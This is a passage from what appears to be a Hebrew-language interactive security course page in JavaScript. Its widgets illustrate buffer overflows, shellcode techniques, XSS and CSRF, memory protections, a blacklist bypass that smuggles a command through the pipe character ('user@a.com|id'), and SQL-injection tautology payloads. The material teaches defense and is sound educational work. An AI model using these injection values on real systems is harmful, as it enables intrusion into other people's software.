חוצצים המוגדרים כמשתנים גלובליים או סטטיים נשמרים באזור הנתונים הגלובליים (<code>Global/Static Data Area</code>) הממוקם בזיכרון מעל קוד התוכנית ב<strong>כתובות קבועות וידועות מראש</strong>. גלישה מחוצץ גלובלי מאפשרת לתוקף לדרוס מצביע פונקציה סמוך (כגון <code>chunk.process</code>) או לדרוס טבלאות ניהול סמוכות בזיכרון כגון <strong>טבלת ההיסטים הגלובלית (<code>GOT – Global Offset Table</code>)</strong> המשמשת לקישור דינמי של פונקציות ספרייה, או טבלת פונקציות הורסות (<code>Destructors</code>). הצבת <strong>דפי הגנה (Guard Pages)</strong> בין אזור הנתונים הגלובליים לטבלאות אלו בולמת גלישה בין המקטעים!
</p>
</div>
</div>
</div>
<div class="font-mono text-rose-900" dir="ltr">${canonical.replace(/</g,'&lt;').replace(/>/g,'&gt;')} ${hasScript ? '⚡ [EXECUTED BY BROWSER DOM!]' : ''}</div></div>`;
}
}).join('');
if (isSan) {
exp.innerHTML = '🛡️ <strong>הגנה מלאה (קנוניקליזציה + Sanitization):</strong> תחילה תורגמו ייצוגי ה-UNICODE לייצוג קנוני אחיד, ולאחר מכן כל תגיות ה-HTML קודדו לישויות טקסט בטוחות (<code>&amp;lt;</code>) כך שהדפדפן מציג אותן כטקסט ואינו מריץ קוד!';
} else {
exp.innerHTML = '🚨 <strong>פגיעת XSS בדפדפן הקורבן:</strong> מכיוון שהתגובה נכתבה באתר התמים ללא קנוניקליזציה וללא סינון, הדפדפן של הגולשים הבאים מריץ את הסקריפט תחת ה-<code>Same Origin</code> של האתר התמים וחושף את ה-<code>cookie</code> לתוקף!';
}
}
// 7. DEEP COOKIE JAR, SOP & CSRF CONTROLLER
function dcsrf_step(stepNum) {
[1, 2, 3].forEach(n => {
const b = document.getElementById('dcsrf-btn-' + n);
if (b) {
b.className = (n === stepNum)
? "p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-emerald-600 text-white border-emerald-700 text-right"
: "p-3 rounded-2xl font-bold border-2 transition cursor-pointer bg-white text-slate-800 border-emerald-200 hover:bg-emerald-50 text-right";
}
});
const bState = document.getElementById('dcsrf-browser-state');
const bLog = document.getElementById('dcsrf-bank-log');
const aLog = document.getElementById('dcsrf-atk-log');
const balBank = document.getElementById('dcsrf-bal-bank');
const balAtk = document.getElementById('dcsrf-bal-atk');
const exp = document.getElementById('dcsrf-explain');
if (!bState) return;
if (stepNum === 1) {
balBank.textContent = '$5,000'; balAtk.textContent = '$0';
bState.innerHTML = 'המשתמש התחבר ל-<code>mybank.com</code>. הדפדפן שמר בצנצנת העוגיות את מזהה הסשן <code>session=xyz123</code> המשויך ל-Origin של הבנק.';
bLog.textContent = 'POST /login -> 200 OK\nSet-Cookie: session=xyz123';
aLog.textContent = '[Waiting for victim interaction...]';
exp.innerHTML = '📌 <strong>שלב 1 (שמירת ה-Cookie בדפדפן):</strong> מרגע שהמשתמש הזדהה מול האתר, הדפדפן שומר את ה-<code>cookie</code> ומצרף אותו לבקשות אל אותו אתר.';
} else if (stepNum === 2) {
balBank.textContent = '$5,000'; balAtk.textContent = '$0';
bState.innerHTML = 'המשתמש פתח כרטיסייה של <code>evil.com</code>. הסקריפט ב-<code>evil.com</code> ניסה לקרוא את <code>document.cookie</code> של <code>mybank.com</code> — <strong>ונחסם מיד על ידי הדפדפן!</strong>';
bLog.textContent = '[No cross-origin read allowed by browser SOP]';
aLog.textContent = 'fetch("https://mybank.com/account")\n-> BLOCKED BY SAME ORIGIN POLICY!';
exp.innerHTML = '🛡️ <strong>שלב 2 (מדיניות Same Origin Policy בפעולה):</strong> הדפדפן מאפשר לסקריפט לגשת אך ורק לאובייקטים הנמצאים באותו אתר שבו רץ הסקריפט, ולכן אתר זר אינו יכול לקרוא ישירות את המידע או העוגיות של אתר הבנק.';
} else {
balBank.textContent = '$4,000'; balAtk.textContent = '$1,000';
bState.innerHTML = 'התוקף עוקף את ה-SOP בשתי דרכים: <strong>(א) ב-XSS:</strong> שותל סקריפט בתוך דפי האתר התמים עצמו (אותו Origin!) הגונב את ה-Cookie; <strong>(ב) ב-CSRF:</strong> גורם לדפדפן לשלוח בקשת העברה ל-<code>mybank.com</code> שהדפדפן מצרף אליה אוטומטית את ה-Cookie!';
bLog.textContent = 'POST /transfer?to=attacker&amt=1000\nCookie: session=xyz123 (Attached!)\n-> Transferred $1,000!';
aLog.textContent = '[Exploit Succeeded!]\nCookie/Session abused via Same-Origin XSS or Cross-Site Request!';
exp.innerHTML = '⚡ <strong>שלב 3 (מדוע XSS ו-CSRF מצליחים מול SOP?):</strong> ב-<strong>XSS</strong> הקוד הזדוני רץ מתוך האתר התמים עצמו ולכן ה-SOP מעניקה לו גישה מלאה ל-<code>cookie</code>; וב-<strong>CSRF</strong> התוקף מנצל את העובדה שהדפדפן מצרף את ה-<code>cookie</code> אוטומטית לכל בקשה שנשלחת לשרת הבנק!';
}
}
document.addEventListener('DOMContentLoaded', () => {
renderShellcodeExplorer();
renderDefensesExplorer();
renderPillarsExplorer();
});
/* ==========================================================================
UPGRADED INTERACTIVE VISUAL SIMULATION RENDERERS (SINGLE-GLANCE, NO SCROLL)
========================================================================== */
let mini11_espOffset = 24;
function mini11_updateSlider(val) {
mini11_espOffset = parseInt(val, 10);
const lbl = document.getElementById('mini11-slider-lbl');
const res = document.getElementById('mini11-slider-res');
const ptr = document.getElementById('mini11-svg-ptr');
const addrHex = '0xBFFFF6' + (0xB0 + mini11_espOffset).toString(16).toUpperCase();
if (lbl) lbl.textContent = addrHex + ' (היסט +' + mini11_espOffset + ' בתים)';
if (ptr) {
const xPos = 40 + Math.round((mini11_espOffset / 96) * 620);
ptr.setAttribute('transform', 'translate(' + xPos + ', 18)');
}
if (!res) return;
if (mini11_espOffset < 64) {
res.className = 'p-2.5 rounded-xl bg-emerald-50 border border-emerald-300 text-emerald-950 text-xs font-bold';
res.innerHTML = '✅ נחיתה בתוך מגלשת ה-NOPs (בית #' + mini11_espOffset + ' מתוך 64): המעבד מבצע פקודות סרק <code>0x90</code> בזו אחר זו ומחליק בבטחה עד לתחילת ה-Shellcode בהיסט +64!';
} else if (mini11_espOffset === 64) {
res.className = 'p-2.5 rounded-xl bg-indigo-50 border border-indigo-300 text-indigo-950 text-xs font-bold';
res.innerHTML = '🎯 פגיעה מדויקת בתחילת ה-Shellcode (היסט +64: <code>jmp find</code>): הקוד הזדוני מתחיל לרוץ מיד!';
} else {
res.className = 'p-2.5 rounded-xl bg-rose-50 border border-rose-300 text-rose-950 text-xs font-bold';
res.innerHTML = '💥 נחיתה מאוחרת מדי (היסט +' + mini11_espOffset + ' – דילגת על תחילת ה-Shellcode!): המעבד נוחת באמצע הקוד או המחרוזת והתוכנית קורסת (Segmentation Fault).';
}
}
function mini11_select(topic) {
['nop', 'jmpcall', 'xor'].forEach(k => {
const b = document.getElementById('mini11-btn-' + k);
if (b) b.className = (k === topic) ? 'mini-btn bg-indigo-600 text-white shadow-xs' : 'mini-btn bg-white text-indigo-900 border-indigo-200 hover:bg-indigo-50';
});
const strip = document.getElementById('mini11-MemoryStrip');
const exp = document.getElementById('mini11-explain');
if (!strip || !exp) return;
if (topic === 'nop') {
strip.className = 'w-full';
strip.innerHTML = `
<div class="bg-white p-3.5 rounded-2xl border border-indigo-200 space-y-2.5">
<div class="flex flex-wrap items-center justify-between gap-2 text-xs">
<span class="font-black text-indigo-950">🎚️ הזיזו את כתובת הקפיצה המשוערת (Return Address &rarr; Stack Pointer):</span>
<span id="mini11-slider-lbl" class="font-mono font-bold text-indigo-700 bg-indigo-50 px-2.5 py-0.5 rounded-lg border border-indigo-200" dir="ltr">0xBFFFF6C8 (היסט +24 בתים)</span>
</div>
<input type="range" min="0" max="90" value="24" oninput="mini11_updateSlider(this.value)" class="w-full accent-indigo-600 cursor-pointer h-2 bg-indigo-100 rounded-lg">
<svg viewBox="0 0 700 105" class="w-full h-auto font-sans">
<rect x="35" y="42" width="410" height="44" rx="8" fill="#d1fae5" stroke="#10b981" stroke-width="2"/>
<text x="240" y="62" fill="#065f46" font-size="11" font-weight="900" text-anchor="middle">מגלשת NOPs (64 בתים של 0x90 – No Operation)</text>
<text x="240" y="77" fill="#047857" font-size="9.5" font-family="monospace" text-anchor="middle">90 90 90 90 ... מחליק קדימה אל הקוד הזדוני &rarr;</text>
<rect x="449" y="42" width="135" height="44" rx="8" fill="#e0e7ff" stroke="#6366f1" stroke-width="2"/>
<text x="516" y="62" fill="#312e81" font-size="11" font-weight="900" text-anchor="middle">גוף ה-Shellcode</text>
<text x="516" y="77" fill="#4338ca" font-size="9" font-family="monospace" text-anchor="middle">jmp find / xor / int 0x80</text>
<rect x="588" y="42" width="80" height="44" rx="8" fill="#fef3c7" stroke="#f59e0b" stroke-width="2"/>
<text x="628" y="62" fill="#92400e" font-size="10.5" font-weight="900" text-anchor="middle">"/bin/sh"</text>
<text x="628" y="77" fill="#b45309" font-size="9" font-family="monospace" text-anchor="middle">מחרוזת יעד</text>
<g id="mini11-svg-ptr" transform="translate(195, 18)">
<rect x="-42" y="-14" width="84" height="20" rx="6" fill="#be123c"/>
<text x="0" y="0" fill="#ffffff" font-size="9.5" font-weight="bold" text-anchor="middle">נחיתת EIP ⬇️</text>
<polygon points="0,22 -6,10 6,10" fill="#be123c"/>
</g>
</svg>
<div id="mini11-slider-res" class="p-2.5 rounded-xl bg-emerald-50 border border-emerald-300 text-emerald-950 text-xs font-bold">
✅ נחיתה בתוך מגלשת ה-NOPs (בית #24 מתוך 64): המעבד מבצע פקודות סרק <code>0x90</code> בזו אחר זו ומחליק בבטחה עד לתחילת ה-Shellcode בהיסט +64!
</div>
</div>`;
exp.innerHTML = '🎯 <strong>1. מגלשת NOPs ופתרון אי-הוודאות ב-Stack Pointer:</strong> מכיוון שקשה לדעת את הערך המדויק של ה-Stack Pointer על הבית הבודד, ריפוד תחילת החוצץ בפקודות <code>NOP (0x90)</code> מבטיח שכל קפיצה לכתובת מקורבת בתוך המגלשה תחליק ישירות אל תחילת ה-Shellcode!';
} else if (topic === 'jmpcall') {
strip.className = 'w-full';
strip.innerHTML = `
<div class="bg-white p-3.5 rounded-2xl border border-indigo-200">
<svg viewBox="0 0 700 125" class="w-full h-auto font-sans">
<rect x="20" y="38" width="120" height="50" rx="10" fill="#f1f5f9" stroke="#94a3b8" stroke-width="1.5"/>
<text x="80" y="60" fill="#475569" font-size="11" font-weight="bold" text-anchor="middle">[NOPs 0x90]</text>
<text x="80" y="76" fill="#64748b" font-size="9" text-anchor="middle">מגלשת כניסה</text>
<rect x="155" y="38" width="125" height="50" rx="10" fill="#e0e7ff" stroke="#4f46e5" stroke-width="2"/>
<text x="217" y="58" fill="#312e81" font-size="11" font-weight="900" text-anchor="middle">1. jmp find</text>
<text x="217" y="75" fill="#4338ca" font-size="9.5" font-family="monospace" text-anchor="middle">EB 1A (קפוץ לסוף)</text>
<rect x="295" y="38" width="135" height="50" rx="10" fill="#d1fae5" stroke="#059669" stroke-width="2"/>
<text x="362" y="58" fill="#064e3b" font-size="11" font-weight="900" text-anchor="middle">3. cont: pop esi</text>
<text x="362" y="75" fill="#047857" font-size="9.5" text-anchor="middle">שולף מהמחסנית את כתובת המחרוזת!</text>
<rect x="445" y="38" width="125" height="50" rx="10" fill="#fef3c7" stroke="#d97706" stroke-width="2"/>
<text x="507" y="58" fill="#92400e" font-size="11" font-weight="900" text-anchor="middle">2. find: call cont</text>
<text x="507" y="75" fill="#b45309" font-size="9.5" text-anchor="middle">דוחף כתובת הבאה למחסנית!</text>
<rect x="585" y="38" width="100" height="50" rx="10" fill="#ffe4e6" stroke="#e11d48" stroke-width="2"/>
<text x="635" y="58" fill="#881337" font-size="11" font-weight="900" text-anchor="middle">"/bin/sh"</text>
<text x="635" y="75" fill="#be123c" font-size="9" text-anchor="middle">הבית הבא בזיכרון!</text>
<path d="M 217 38 C 280 5, 440 5, 507 36" fill="none" stroke="#4f46e5" stroke-width="2.5" stroke-dasharray="5,4"/>
<text x="362" y="16" fill="#4f46e5" font-size="9.5" font-weight="bold" text-anchor="middle">שלב 1: קפיצה קדימה ל-find</text>
<path d="M 507 88 C 460 118, 405 118, 362 90" fill="none" stroke="#059669" stroke-width="2.5"/>
<text x="435" y="116" fill="#059669" font-size="9.5" font-weight="bold" text-anchor="middle">שלב 2: call cont דוחף את כתובת "/bin/sh" למחסנית וחוזר ל-cont!</text>
</svg>
</div>`;
exp.innerHTML = '🔗 <strong>2. טריק הקפיצה <code>jmp find</code> ואז <code>call cont</code> (Position-Independent Code):</strong> פקודת <code>call cont</code> בחומרה דוחפת אוטומטית למחסנית את כתובת הבית הבא אחריה (כתובת החזרה) — והבית הבא שאחרי <code>call cont</code> הוא בדיוק <strong>כתובת המחרוזת <code>"/bin/sh"</code></strong>! מיד ב-<code>cont</code> שולפים אותה עם <code>pop esi</code> בלי לדעת מראש היכן החוצץ יושב בזיכרון!';
} else {
strip.className = 'w-full';
strip.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-2 gap-3 text-xs font-mono">
<div class="p-3.5 rounded-2xl bg-rose-50 border-2 border-rose-300 space-y-2">
<div class="flex items-center justify-between font-sans font-black text-rose-900">
<span>❌ ניסיון שגוי: <code>mov eax, 0</code></span>
<span class="px-2 py-0.5 rounded bg-rose-200 text-rose-900 text-[10px]">נכשל ב-strcpy!</span>
</div>
<div class="flex items-center justify-center gap-1.5 py-1" dir="ltr">
<span class="px-2 py-1 rounded bg-emerald-100 border border-emerald-400 text-emerald-900 font-bold">B8</span>
<span class="px-2 py-1 rounded bg-rose-600 text-white font-black animate-pulse">00 (STOP!)</span>
<span class="px-2 py-1 rounded bg-slate-200 text-slate-400 line-through">00</span>
<span class="px-2 py-1 rounded bg-slate-200 text-slate-400 line-through">00</span>
<span class="px-2 py-1 rounded bg-slate-200 text-slate-400 line-through">00</span>
</div>
<p class="font-sans text-[11px] text-rose-900 leading-relaxed">פונקציית ההעתקה ב-C (<code>strcpy</code> / <code>gets</code> / <code>sprintf</code>) מפרשת את הבית <code>0x00</code> כ<strong>תו סיום מחרוזת (Null Terminator)</strong> ועוצרת מיד! המשך ה-Shellcode וכתובת החזרה כלל לא מועתקים.</p>
</div>
<div class="p-3.5 rounded-2xl bg-emerald-50 border-2 border-emerald-400 space-y-2">
<div class="flex items-center justify-between font-sans font-black text-emerald-950">
<span>✅ הפתרון ב-Shellcode: <code>xor eax, eax</code></span>
<span class="px-2 py-0.5 rounded bg-emerald-200 text-emerald-900 text-[10px]">מועתק במלואו!</span>
</div>
<div class="flex items-center justify-center gap-2 py-1" dir="ltr">
<span class="px-3 py-1 rounded bg-emerald-600 text-white font-black">31</span>
<span class="px-3 py-1 rounded bg-emerald-600 text-white font-black">C0</span>
<span class="text-emerald-800 font-sans font-bold text-[11px]">&rarr; EAX = 0x00000000 (ללא אף בית 0!)</span>
</div>
<p class="font-sans text-[11px] text-emerald-950 leading-relaxed">פעולת XOR של אוגר עם עצמו מאפסת את כל הסיביות של <code>eax</code> ל-<code>0</code>, אך קוד המכונה שלה (<code>31 C0</code>) אינו מכיל אף בית אפס ולכן עובר במלואו בהעתקת מחרוזת!</p>
</div>
</div>`;
exp.innerHTML = '⚡ <strong>3. מדוע אסור להחליף את <code>xor eax, eax</code> ב-<code>mov eax, 0</code>?</strong> שתילת הקבוע <code>0</code> בקוד המכונה מכניסה בתי <code>0x00</code> שחותכים את מחרוזת הקלט בשפת C; הפקודה <code>xor eax, eax</code> מאפסת את האוגר בצורה נקייה מבתים מאופסים.';
}
}
let mini12_curIter = 5;
function mini12_step(maxI) {
mini12_curIter = maxI;
const bSafe = document.getElementById('mini12-btn-safe');
const bOff = document.getElementById('mini12-btn-off');
if (bSafe) bSafe.className = (maxI === 4) ? 'px-3.5 py-2 rounded-xl text-xs font-black bg-emerald-600 text-white border border-emerald-700 cursor-pointer transition shadow-xs' : 'px-3.5 py-2 rounded-xl text-xs font-bold bg-white text-slate-700 border border-emerald-200 hover:bg-emerald-50 cursor-pointer transition';
if (bOff) bOff.className = (maxI === 5) ? 'px-3.5 py-2 rounded-xl text-xs font-black bg-rose-600 text-white border border-rose-700 cursor-pointer transition shadow-xs' : 'px-3.5 py-2 rounded-xl text-xs font-bold bg-white text-slate-700 border border-emerald-200 hover:bg-emerald-50 cursor-pointer transition';
const d = document.getElementById('mini12-display');
if (!d) return;
const chars = ["'a'", "'b'", "'c'", "'d'", "'e'"];
let cellsHtml = chars.map((c, idx) => {
const active = idx <= maxI;
return `<div class="p-2 rounded-xl border-2 ${active ? 'bg-emerald-50 border-emerald-400 text-emerald-950' : 'bg-slate-50 border-slate-200 text-slate-400'} text-center font-mono">
<div class="text-[10px] text-slate-500">buf2[${idx}]</div>
<div class="text-sm font-black mt-0.5">${active ? c : '?'}</div>
<div class="text-[9px] text-emerald-700">i = ${idx} ✓</div>
</div>`;
}).join('');
const isOverflow = (maxI >= 5);
const ebpCell = `<div class="p-2 rounded-xl border-2 ${isOverflow ? 'bg-rose-100 border-rose-500 text-rose-950 scale-105 shadow-md' : 'bg-indigo-50 border-indigo-300 text-indigo-950'} text-center font-mono transition-all">
<div class="text-[10px] font-bold">${isOverflow ? 'buf2[5] דורס LSB!' : 'Saved EBP (LSB)'}</div>
<div class="text-sm font-black mt-0.5">${isOverflow ? "0x00 ('\\0')" : '0x28'}</div>
<div class="text-[9px] font-sans font-bold ${isOverflow ? 'text-rose-700' : 'text-indigo-700'}">${isOverflow ? 'EBP: 0xBFFFF700 💥' : 'EBP: 0xBFFFF728 ✓'}</div>
</div>`;
d.innerHTML = `
<div class="flex flex-wrap items-center justify-between gap-2 mb-2">
<span class="font-bold text-slate-800 text-xs">🎚️ בחרו איטרציה בלולאה (<code>i = 0 .. ${maxI}</code>):</span>
<div class="flex gap-1.5" dir="ltr">
${[0,1,2,3,4,5].map(k => `<button onclick="mini12_step(${k})" class="px-2.5 py-1 rounded-lg font-mono text-xs font-bold cursor-pointer border ${k === maxI ? (k === 5 ? 'bg-rose-600 text-white border-rose-700' : 'bg-emerald-600 text-white border-emerald-700') : 'bg-slate-100 text-slate-700 border-slate-300 hover:bg-slate-200'}">i=${k}</button>`).join('')}
</div>
</div>
<div class="grid grid-cols-2 sm:grid-cols-6 gap-2 text-xs" dir="ltr">${cellsHtml}${ebpCell}</div>
<div class="p-3 rounded-xl ${isOverflow ? 'bg-rose-50 border border-rose-300 text-rose-950' : 'bg-emerald-50 border border-emerald-200 text-emerald-950'} text-xs leading-relaxed">
${isOverflow
? '🚨 <strong>איטרציה שישית (<code>i = 5</code> בתנאי השגוי <code>i &lt;= 5</code>):</strong> הכתיבה ל-<code>buf2[5]</code> מעתיקה את תו סיום המחרוזת של <code>buf1</code> (<code>0x00</code>) ישירות על <strong>הבית הפחות משמעותי (LSB) של Saved EBP</strong>! כתוצאה מכך מצביע מסגרת המחסנית מוסט מ-<code>0xBFFFF728</code> אל <code>0xBFFFF700</code> (בתוך החוצץ של התוקף), ובעת חזרת הפונקציה הקוראת תישלף משם כתובת חזרה מזויפת!'
: '✅ <strong>איטרציה חוקית (<code>i = 0..' + maxI + '</code> בתנאי <code>i &lt; 5</code>):</strong> ההעתקה נשארת בתוך 5 התאים המוקצים של <code>buf2[0..4]</code>, ומצביע המסגרת השמור <code>Saved EBP (0xBFFFF728)</code> נותר שלם ומוגן.'}
</div>`;
}
let mini22_state = { dep: true, aslr: false, canary: false, atk: 'rop' };
function mini22_toggle(key, val) {
if (key === 'atk') mini22_state.atk = val;
else mini22_state[key] = !mini22_state[key];
mini22_renderCustom();
}
function mini22_mode(m) {
['dep', 'aslr', 'canary'].forEach(k => {
const b = document.getElementById('mini22-btn-' + k);
if (b) b.className = (k === m) ? 'mini-btn bg-indigo-600 text-white shadow-xs' : 'mini-btn bg-white text-indigo-900 border-indigo-200 hover:bg-indigo-50';
});
if (m === 'dep') mini22_state = { dep: true, aslr: false, canary: false, atk: 'rop' };
else if (m === 'aslr') mini22_state = { dep: true, aslr: true, canary: false, atk: 'rop' };
else mini22_state = { dep: true, aslr: true, canary: true, atk: 'rop' };
mini22_renderCustom();
}
function mini22_renderCustom() {
const v = document.getElementById('mini22-view');
if (!v) return;
const { dep, aslr, canary, atk } = mini22_state;
let outcome = '';
let badge = '';
let colorCls = '';
if (canary) {
outcome = '🛡️ <strong>המתקפה נבלמת עוד לפני הקפיצה הראשונה!</strong> כדי לשתול את כתובת החזרה או את שרשרת הגאדג\'טים על המחסנית, התוקף דורס את ה-<strong>Canary</strong>. הבדיקה שלפני הפקודה <code>ret</code> מזהה שהקנרית השתנתה ועוצרת מיד את התהליך!';
badge = 'נבלם ע"י Stack Canary ✓';
colorCls = 'bg-emerald-50 border-emerald-400 text-emerald-950';
} else if (atk === 'shellcode' && dep) {
outcome = '🛡️ <strong>הזרקת ה-Shellcode נבלמת ע"י DEP/NX!</strong> המחסנית מסומנת כנתונים בלבד (ללא הרשאת Execute), ולכן ברגע שהמעבד קופץ לחוצץ במחסנית מתרחשת חריגת חומרה.';
badge = 'נבלם ע"י DEP/NX ✓';
colorCls = 'bg-emerald-50 border-emerald-400 text-emerald-950';
} else if (atk === 'ret2libc' && aslr) {
outcome = '⚠️ <strong>Return to System Call נבלמת רובה ע"י ASLR!</strong> פונקציות הספרייה שינו מיקום בזיכרון, והתוקף נותר רק עם פונקציות בודדות במיקום ידוע (דרייברים/צד שלישי) שלרוב אינן שימושיות כפונקציה שלמה.';
badge = 'מוגבל מאוד ע"י ASLR';
colorCls = 'bg-amber-50 border-amber-400 text-amber-950';
} else if (atk === 'rop' && aslr) {
outcome = '🚨 <strong>מתקפת ה-ROP מצליחה גם מול DEP וגם מול ASLR!</strong> הגאדג\'טים נמצאים במקטע קוד חוקי (עוקף DEP), והתוקף מרכיב אותם מקטעי קוד שיושבים במקומות ידועים בזיכרון כגון <strong>דרייברים או תוכנות צד שלישי</strong> (עוקף ASLR)!';
badge = 'ה-ROP מצליח! 💥';
colorCls = 'bg-rose-50 border-rose-400 text-rose-950';
} else {
outcome = '🚨 <strong>המתקפה מצליחה!</strong> בהיעדר קנרית ובהיעדר הגנה מתאימה מול סוג התקיפה שנבחר, התוקף משתלט על זרימת הביצוע של התוכנית.';
badge = 'התקיפה מצליחה! 💥';
colorCls = 'bg-rose-50 border-rose-400 text-rose-950';
}
v.innerHTML = `
<div class="grid grid-cols-1 md:grid-cols-2 gap-3 text-xs">
<div class="p-3 rounded-xl bg-slate-50 border border-slate-200 space-y-2">
<div class="font-black text-slate-800">⚔️ 1. בחרו שיטת תקיפה:</div>
<div class="flex flex-wrap gap-1.5">
<button onclick="mini22_toggle('atk','shellcode')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${atk==='shellcode'?'bg-indigo-600 text-white border-indigo-700':'bg-white text-slate-700 border-slate-300'}">Shellcode במחסנית</button>
<button onclick="mini22_toggle('atk','ret2libc')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${atk==='ret2libc'?'bg-indigo-600 text-white border-indigo-700':'bg-white text-slate-700 border-slate-300'}">Return to System Call</button>
<button onclick="mini22_toggle('atk','rop')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${atk==='rop'?'bg-indigo-600 text-white border-indigo-700':'bg-white text-slate-700 border-slate-300'}">שרשור גאדג'טים (ROP)</button>
</div>
</div>
<div class="p-3 rounded-xl bg-slate-50 border border-slate-200 space-y-2">
<div class="font-black text-slate-800">🛡️ 2. הפעילו/כבו שכבות הגנה בזמן ריצה:</div>
<div class="flex flex-wrap gap-1.5">
<button onclick="mini22_toggle('dep')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${dep?'bg-emerald-600 text-white border-emerald-700':'bg-white text-slate-500 border-slate-300'}">${dep?'✓':'✗'} DEP / NX</button>
<button onclick="mini22_toggle('aslr')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${aslr?'bg-emerald-600 text-white border-emerald-700':'bg-white text-slate-500 border-slate-300'}">${aslr?'✓':'✗'} ASLR</button>
<button onclick="mini22_toggle('canary')" class="px-2.5 py-1.5 rounded-lg font-bold cursor-pointer border ${canary?'bg-emerald-600 text-white border-emerald-700':'bg-white text-slate-500 border-slate-300'}">${canary?'✓':'✗'} Stack Canary</button>
</div>
</div>
</div>
<div class="p-3.5 rounded-xl border-2 ${colorCls} flex flex-col gap-1.5">
<div class="flex items-center justify-between">
<span class="font-black text-sm">תוצאת המפגש במחסנית ובמעבד:</span>
<span class="px-2.5 py-0.5 rounded-full text-xs font-black bg-white/80 border">${badge}</span>
</div>
<p class="leading-relaxed">${outcome}</p>
</div>`;
}
function mini32_test(mode) {
const bSemi = document.getElementById('mini32-btn-semi');
const bPipe = document.getElementById('mini32-btn-pipe');
const bWhite = document.getElementById('mini32-btn-white');
if (bSemi) bSemi.className = (mode === 'semi') ? 'mini-btn bg-amber-600 text-white' : 'mini-btn bg-white text-amber-900 border-amber-300';
if (bPipe) bPipe.className = (mode === 'pipe') ? 'mini-btn bg-rose-600 text-white' : 'mini-btn bg-white text-rose-900 border-rose-300';
if (bWhite) bWhite.className = (mode === 'whitelist') ? 'mini-btn bg-emerald-600 text-white' : 'mini-btn bg-white text-emerald-900 border-emerald-300';
const v = document.getElementById('mini32-view');
if (!v) return;
const badChars = "/ ;[]<>&\t";
const sample = (mode === 'semi') ? "user@a.com;id" : "user@a.com|id";
const charBoxes = sample.split('').map(ch => {
const isBadInList = badChars.includes(ch);
const isUnlistedDanger = (ch === '|');
if (mode === 'whitelist') {
const ok = /[a-zA-Z0-9@._-]/.test(ch);
return `<div class="px-2 py-1.5 rounded-lg border-2 font-mono text-center ${ok ? 'bg-emerald-50 border-emerald-300 text-emerald-900' : 'bg-rose-600 text-white border-rose-700 font-black scale-110'}">
<div class="text-xs">${ch}</div>
<div class="text-[9px] font-sans">${ok ? 'תקין' : 'נדחה!'}</div>
</div>`;
}
return `<div class="px-2 py-1.5 rounded-lg border-2 font-mono text-center ${isBadInList ? 'bg-amber-100 border-amber-500 text-amber-950 font-black' : (isUnlistedDanger ? 'bg-rose-100 border-rose-500 text-rose-950 font-black scale-110' : 'bg-slate-50 border-slate-200 text-slate-700')}">
<div class="text-xs">${ch === ';' ? '; &rarr; _' : ch}</div>
<div class="text-[9px] font-sans">${isBadInList ? 'ב-bad_chars' : (isUnlistedDanger ? 'חמק!' : 'רגיל')}</div>
</div>`;
}).join('');
if (mode === 'semi') {
v.innerHTML = `
<div class="font-bold text-amber-900">1. סריקת <code>strcspn(cp, bad_chars)</code> על הקלט: <code dir="ltr">user@a.com;id</code></div>
<div class="flex flex-wrap gap-1.5 py-1 justify-center" dir="ltr">${charBoxes}</div>
<div class="font-mono text-xs bg-amber-50 p-2.5 rounded-xl border border-amber-200" dir="ltr">Result: "user@a.com_id" &rarr; Sendmail user@a.com_id (התו ; הוחלף ב-'_')</div>
<p class="text-xs text-slate-700">התו <code>;</code> נמצא ברשימה השחורה <code>bad_chars = "/ ;[]&lt;&gt;&amp;\\t"</code> ולכן הוחלף ב-<code>'_'</code>. אך לחצו על מצב 2 כדי לראות מה קורה עם תו ה-Pipe <code>|</code>!</p>`;
} else if (mode === 'pipe') {
v.innerHTML = `
<div class="font-bold text-rose-900">2. עקיפת לולאת <code>strcspn</code> באמצעות תו הצינור (Pipe): <code dir="ltr">user@a.com|id</code></div>
<div class="flex flex-wrap gap-1.5 py-1 justify-center" dir="ltr">${charBoxes}</div>
<div class="font-mono text-xs bg-rose-50 p-2.5 rounded-xl border border-rose-300 text-rose-900 font-bold" dir="ltr">Result: "user@a.com|id" (Unchanged!) &rarr; popen("Sendmail user@a.com|id") &rarr; uid=0(root) 💥</div>
<p class="text-xs text-slate-700">התו <code>|</code> (וכן ירידת שורה <code>\\n</code> או גרש הפוך <code>\`</code>) <strong>אינו מופיע ב-<code>bad_chars</code></strong>! הלולאה מדלגת עליו והפקודה הזדונית מורצת ב-<code>shell</code>!</p>`;
} else {
v.innerHTML = `
<div class="font-bold text-emerald-900">3. הגנה הרמטית: פונקציית שירות מבוססת רשימה לבנה (Whitelist) והימנעות מ-Shell</div>
<div class="flex flex-wrap gap-1.5 py-1 justify-center" dir="ltr">${charBoxes}</div>
<div class="font-mono text-xs bg-emerald-50 p-2.5 rounded-xl border border-emerald-300 text-emerald-900 font-bold" dir="ltr">ValidateEmailWhitelist("user@a.com|id") &rarr; BLOCKED (Illegal character '|') 🛡️</div>
<p class="text-xs text-slate-700">במקום לנחש תווים אסורים (Blacklist), פונקציית השירות מאשרת אך ורק תווים חוקיים של כתובת אימייל במבנה תקני ומונעת לחלוטין הזרקת פקודות.</p>`;
}
}
function mini42_inject(eqType) {
['1', '2', '3', '4'].forEach((n, idx) => {
const keys = ['2>1', 'a=a', 'test', '6=6'];
const b = document.getElementById('mini42-btn-' + n);
if (b) b.className = (keys[idx] === eqType) ? 'mini-btn bg-amber-600 text-white shadow-xs' : 'mini-btn bg-white text-amber-900 border-amber-300 hover:bg-amber-50';
});
const map = {
'2>1': { raw: "2026-01-01' OR 2>1 --", expr: "2 > 1", desc: "השוואה חשבונית שתמיד מתקיימת (2 גדול מ-1)" },
'a=a': { raw: "2026-01-01' OR 'a'='a", expr: "'a' = 'a'", desc: "שוויון מחרוזות שקול ל-1=1 שאינו מכיל ספרות כלל" },
'test': { raw: "2026-01-01' OR 'test'='te'+'st", expr: "'test' = 'te'+'st'", desc: "שרשור מחרוזות דינמי שהמנוע מחשב ל-'test'='test' (TRUE)" },
'6=6': { raw: "2026-01-01' OR 6=6 --", expr: "6 = 6", desc: "טאוטולוגיה מספרית חלופית העוקפת חסימה טכנית של 1=1" }
};
const cur = map[eqType] || map['2>1'];
